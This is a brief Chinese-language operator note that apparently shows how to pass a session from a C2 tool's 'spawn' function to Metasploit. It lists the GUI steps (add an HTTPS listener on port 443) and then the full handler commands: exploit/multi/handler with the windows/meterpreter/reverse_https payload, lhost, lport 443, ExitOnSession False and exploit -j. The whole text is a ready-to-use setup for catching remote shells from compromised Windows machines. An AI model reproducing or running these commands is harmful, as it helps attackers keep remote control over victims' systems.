选中目标点击spawn

点击add 添加https 远程IP  端口443

点击choose


use exploit/multi/handler

set payload windows/meterpreter/reverse_https

set lhost 127.0.0.1

set ExitOnSession False

set lport 443

exploit -j

